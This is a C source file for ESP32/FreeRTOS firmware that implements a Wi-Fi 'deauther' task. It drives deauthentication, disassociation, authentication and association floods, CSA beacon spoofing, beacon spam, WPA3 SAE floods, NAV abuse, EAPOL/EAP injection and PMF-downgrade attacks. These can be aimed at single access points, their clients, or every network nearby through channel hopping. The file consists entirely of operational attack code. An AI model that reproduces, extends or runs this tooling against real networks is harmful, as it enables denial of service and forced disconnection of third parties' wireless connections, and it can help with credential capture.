#include <freertos/FreeRTOS.h>
#include <esp_system.h>
#include <esp_log.h>
#include <rom/ets_sys.h>
#include <esp_timer.h>
#include <string.h>
#include <esp_random.h>
#include "deauther.h"
#include "utils.h"
#include "wifi_attacks.h"
#include "wifiMng.h"




#define DEAUTHER_TASK_PRIO 5
// Syncronization times
#define CHANNEL_SWITCH_DELAY 12   // Channel switch assestment time
#define ATTACK_WINDOW        80  // RCO duration
#define SOFTAP_REST_TIME     180   // Home channel time
#define SINGLE_TARGET_ROOM   80

static const char *TAG = "DEAUTHER";
static TaskHandle_t deauther_task_handle = NULL;
static deauther_attack_type_t current_attack_type = DEAUTHER_ATTACK_DEAUTH_FRAME;

// Global variables
static uint8_t random_mac[6];
static const uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
static const uint8_t reason_code = 0x07;
static volatile bool deauther_running = false;

/* AP info copy */
static aps_info_t aps = {0};
/* Clients list copy */
static client_list_t clients = {0};


/**
 * @brief Helper per calcolare un canale di switch valido per l'attacco CSA
 */
static uint8_t get_csa_switch_channel(uint8_t current_channel) {
    if (current_channel >= 1 && current_channel < 14) {
        return (current_channel % 13) + 1;
    } else if (current_channel >= 36) {
        return (current_channel == 165) ? 36 : current_channel + 4;
    }
    return 1;
}


/**
 * @brief Helper function that executes the selected attack on a specific BSSID
 * Assumes the radio is already on the correct channel!
 */
static void execute_attack_on_target(const uint8_t *ap_bssid, const char *ap_ssid, uint8_t ap_channel)
{
    wifi_sniffer_get_clients(&clients);
    bool clients_targeted = false;

    switch (current_attack_type) 
    {
        // --- ATTACCHI IBRIDI (Client Specifici -> Fallback Broadcast) ---
        case DEAUTHER_ATTACK_DEAUTH_FRAME:
        {
            if (clients.count > 0) {
                for (int c = 0; c < clients.count; c++) {
                    if (memcmp(clients.client[c].bssid, ap_bssid, 6) == 0) {
                        wifi_attack_deauth_basic(clients.client[c].mac, ap_bssid, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if (!clients_targeted) {
                wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
            }
            break;
        }

        case DEAUTHER_ATTACK_DISASSOC_FRAME:
        {
            if (clients.count > 0) {
                for (int c = 0; c < clients.count; c++) {
                    if (memcmp(clients.client[c].bssid, ap_bssid, 6) == 0) {
                        wifi_attack_send_disassoc(ap_bssid, clients.client[c].mac, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if (!clients_targeted) {
                wifi_attack_send_disassoc(ap_bssid, broadcast_mac, reason_code);
            }
            break;
        }

        case DEAUTHER_ATTACK_BROADCAST_FLOOD:
        {
            if (clients.count > 0) {
                for (int c = 0; c < clients.count; c++) {
                    if (memcmp(clients.client[c].bssid, ap_bssid, 6) == 0) {
                        wifi_attack_deauth_basic(clients.client[c].mac, ap_bssid, reason_code);
                        wifi_attack_send_disassoc(ap_bssid, clients.client[c].mac, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if (!clients_targeted) {
                wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
                wifi_attack_send_disassoc(ap_bssid, broadcast_mac, reason_code);
            }
            break;
        }

        // --- ATTACCHI BASATI SULL'AP ---
        case DEAUTHER_ATTACK_AUTH_FLOOD:
        {
            wifi_attack_send_auth_frame(ap_bssid, random_mac);
            break;
        }

        case DEAUTHER_ATTACK_ASSOC_FLOOD:
        {
            wifi_attack_send_auth_frame(ap_bssid, random_mac);
            wifi_attack_send_assoc_req(ap_bssid, random_mac);
            break;
        }

        case DEAUTHER_ATTACK_CSA_SPOOFING:
        {
            uint8_t new_chanel = get_csa_switch_channel(ap_channel);
            wifi_attack_send_csa_beacon(ap_bssid, ap_bssid, new_chanel); 
            break;
        }

        case DEAUTHER_ATTACK_BEACON_SPAM:
        {
            if (ap_ssid != NULL && strlen(ap_ssid) > 0) {
                wifi_attack_deauth_client_negative_tx_power(ap_bssid, ap_channel, ap_ssid);
            }
            break;
        }

        case DEAUTHER_ATTACK_WPA3_SAE_FLOOD:
        {
            wifi_attack_wpa3_sae_flood(ap_bssid);
            break;
        }

        case DEAUTHER_ATTACK_NAV_ABUSE:
        {
            wifi_attack_nav_abuse_qos_data_broadcast(ap_bssid);
            break;
        }

        // --- ATTACCHI CLIENT-SPECIFIC ---
        case DEAUTHER_ATTACK_EAPOL_LOGOFF:
        case DEAUTHER_ATTACK_EAPOL_START:
        case DEAUTHER_ATTACK_EAP_FAILURE:
        case DEAUTHER_ATTACK_EAP_ID_SPAM:
        case DEAUTHER_ATTACK_HANDSHAKE_BLOCK:
        {
            if (clients.count > 0) 
            {
                for (uint8_t c = 0; c < clients.count; c++) 
                {
                    if (memcmp(clients.client[c].bssid, ap_bssid, 6) == 0) 
                    {
                        if (current_attack_type == DEAUTHER_ATTACK_EAPOL_LOGOFF)
                            wifi_attack_deauth_ap_eapol_logoff(clients.client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAPOL_START)
                            wifi_attack_deauth_ap_eapol_start(clients.client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAP_FAILURE)
                            wifi_attack_deauth_client_eap_failure(clients.client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAP_ID_SPAM)
                            wifi_attack_deauth_client_eap_rounds(clients.client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_HANDSHAKE_BLOCK)
                            wifi_attack_deauth_client_invalid_PMKID(clients.client[c].mac, ap_bssid);
                    }
                }
            }
            break;
        }

        case DEAUTHER_ATTACK_PMF_DOWNGRADE:
        {
            if (clients.count > 0) {
                for (int c = 0; c < clients.count; c++) {
                    if (memcmp(clients.client[c].bssid, ap_bssid, 6) == 0) {
                        // Inviamo Disassoc (per staccarlo) seguito da Assoc Req legacy
                        wifi_attack_send_disassoc(ap_bssid, clients.client[c].mac, reason_code);
                        // Spoofiamo il client che chiede di connettersi senza PMF
                        wifi_attack_send_assoc_req(ap_bssid, clients.client[c].mac);
                    }
                }
            }
            break;
        }

        default:
            wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
            break;
    }
}


static char dynamic_flood_ssids[64][33] = {
    "Free WiFi", "Starbucks", "FBI Surveillance Van", "Verizon_Free",
    "Drop it like it's Hotspot", "Never Gonna Give You Up", "Connect and Die",
    "Hidden Network", "TP-Link_Guest", "Netgear_Free", "Airport_WiFi", "Public_Access",
    "Virus_Laboratory", "Area_51_Research", "Nuclear_Silo_Control", "Get_Off_My_Lawn",
    "Tesla_Autopilot_Service", "NASA_Sat_Control", "Pentagon_Guest", "Unknown_Device"
};
static int dynamic_flood_count = 20;

static void deauther_send_frames(const target_info_t *target)
{
    if (target == NULL) return;

    if (current_attack_type == DEAUTHER_ATTACK_BEACON_FLOOD) {
        for (int ch = 1; ch <= 13; ch++) {
            wifi_set_channel_safe(ch);
            for (int i = 0; i < 60; i++) {
                char dynamic_ssid[48];
                snprintf(dynamic_ssid, sizeof(dynamic_ssid), "%.24s_%.2X%.2X", 
                    (i < dynamic_flood_count) ? dynamic_flood_ssids[i] : "Get_Hacked",
                    (unsigned int)(esp_random() % 256), (unsigned int)(esp_random() % 256));
                
                wifi_attack_beacon_flood_frame(dynamic_ssid, ch);
                vTaskDelay(pdMS_TO_TICKS(2));
            }

        }
        return;
    }


    esp_fill_random(random_mac, sizeof(random_mac));
    random_mac[0] &= 0xFE; 
    random_mac[0] |= 0x02; 
    bool broadcast_target = isMacBroadcast(target->bssid);
    
    // --- MODALITÀ BROADCAST (Smart Hopping) ---
    if (broadcast_target) 
    {
        esp_err_t ret = wifi_sniffer_get_aps(&aps);
        if (ret != ESP_OK || aps.count == 0) {
            return;
        }
        uint8_t target_channels[MAX_AP];
        uint8_t num_channels = 0;
        for (int i = 0; i < aps.count; i++) 
        {
            uint8_t ch = aps.ap[i].primary;
            bool exists = false;
            for (int k = 0; k < num_channels; k++) {
                if (target_channels[k] == ch) {
                    exists = true; 
                    break;
                }
            }
            if (!exists) {
                target_channels[num_channels++] = ch;
            }
        }
        for (uint8_t j = 0; j < num_channels; j++) 
        {
            uint8_t current_ch = target_channels[j];
            wifi_set_channel_safe(current_ch);

            vTaskDelay(pdMS_TO_TICKS(CHANNEL_SWITCH_DELAY));
            int64_t start_time = esp_timer_get_time();
            for (int i = 0; i < aps.count; i++) 
            {
                if (aps.ap[i].primary == current_ch) 
                {
                    // Burst di pacchetti
                    for(int k=0; k<7; k++) {
                        execute_attack_on_target(aps.ap[i].bssid, (const char*)aps.ap[i].ssid, current_ch);
                        vTaskDelay(pdMS_TO_TICKS(10)); 
                    }
                }
                if ((esp_timer_get_time() - start_time) / 1000 > (ATTACK_WINDOW - 20)) break;
            }
            int64_t elapsed = (esp_timer_get_time() - start_time) / 1000;
            if (elapsed < (ATTACK_WINDOW - CHANNEL_SWITCH_DELAY)) {
                vTaskDelay(pdMS_TO_TICKS((ATTACK_WINDOW - CHANNEL_SWITCH_DELAY) - elapsed));
            }
            /* Wait some time to permit the AP to communicate on his own channel */
            vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME));
        }
    }
    // --- MODALITÀ SINGLE TARGET ---
    else 
    {
        wifi_set_channel_safe(target->channel);

        vTaskDelay(pdMS_TO_TICKS(CHANNEL_SWITCH_DELAY));
        int64_t start_time = esp_timer_get_time();
        while(true) {
            execute_attack_on_target(target->bssid, (const char*)target->ssid, target->channel);
            vTaskDelay(pdMS_TO_TICKS(10)); 
            if ((esp_timer_get_time() - start_time) / 1000 > (ATTACK_WINDOW - 20)) break;
        }
        int64_t elapsed = (esp_timer_get_time() - start_time) / 1000;
        if (elapsed < (ATTACK_WINDOW - CHANNEL_SWITCH_DELAY)) {
            vTaskDelay(pdMS_TO_TICKS((ATTACK_WINDOW - CHANNEL_SWITCH_DELAY) - elapsed));
        }
        /* Wait some time to permit the AP to communicate on his own channel */
        vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME + SINGLE_TARGET_ROOM));
    }
}



static void deauther_task(void *pvParameters)
{
    /* Tick for AP Scan */
    const TickType_t period = pdMS_TO_TICKS(5000);
    TickType_t last = xTaskGetTickCount();

    /* Get target information */
    target_info_t *target = target_get(TARGET_INFO_DEAUTHER);

    if (current_attack_type != DEAUTHER_ATTACK_BEACON_FLOOD) {
        wifi_start_sniffing();
        /* Ensure channel hopping is not running */
        wifi_sniffer_stop_channel_hopping();

        /* First scan to fill APs list */
        wifi_sniffer_scan_fill_aps();
    }

    while(deauther_running)
    {
        deauther_send_frames(target);
        
        if (current_attack_type == DEAUTHER_ATTACK_BEACON_FLOOD) {
            vTaskDelay(pdMS_TO_TICKS(100)); // Just a small rest between flood cycles
        } else {
            vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME));
        }


        /* Scan for APs */
        TickType_t now = xTaskGetTickCount();
        if ((TickType_t)(now - last) >= period) {
            last += period;
            wifi_sniffer_scan_fill_aps();
        }
    }
    vTaskDelete(NULL);
}


void deauther_start(const target_info_t *deauth_target, deauther_attack_type_t attack_type)
{
    if(deauth_target == NULL) {
        ESP_LOGE(TAG, "deauth_target is null.");
        return;
    }

    if( deauther_task_handle != NULL ) {   
        ESP_LOGE(TAG, "Deauther task already started.");
        return;
    }

    current_attack_type = attack_type;
    deauther_running = true;
    target_set(deauth_target, TARGET_INFO_DEAUTHER);
    xTaskCreate(deauther_task, "deauther_task", 4096, NULL, DEAUTHER_TASK_PRIO, &deauther_task_handle);
    ESP_LOGI(TAG, "Deauth Attack Started.");
}

void deauther_set_flood_ssids(const char *ssids_data)
{
    if (ssids_data == NULL) return;
    
    int count = 0;
    char *data_copy = strdup(ssids_data);
    char *token = strtok(data_copy, "\n");
    
    while (token != NULL && count < 64) {
        // Trim whitespace
        while(*token == ' ' || *token == '\r') token++;
        char *end = token + strlen(token) - 1;
        while(end > token && (*end == ' ' || *end == '\r' || *end == '\n')) {
            *end = '\0';
            end--;
        }

        if (strlen(token) > 0) {
            strlcpy(dynamic_flood_ssids[count], token, 33);
            count++;
        }
        token = strtok(NULL, "\n");
    }
    
    if (count > 0) {
        dynamic_flood_count = count;
        ESP_LOGI(TAG, "Beacon Flood SSIDs updated: %d names", count);
    }
    free(data_copy);
}


void deauther_stop(void)
{
    if (deauther_task_handle == NULL)
    {
        ESP_LOGW(TAG, "Deauther task is not running.");
        return;
    }

    deauther_running = false;
    int timeout = 0;
    TaskHandle_t handle = deauther_task_handle;
    while (eTaskGetState(handle) != eDeleted && timeout < 50) {
        vTaskDelay(pdMS_TO_TICKS(100));
        timeout++;
    }
    deauther_task_handle = NULL;
    if (timeout >= 50) {
        vTaskDelete(handle);
    }
    wifi_stop_sniffing();

    ESP_LOGI(TAG, "Deauth Attack Stopped.");
}


bool deauther_is_running(void)
{
    return deauther_running;
}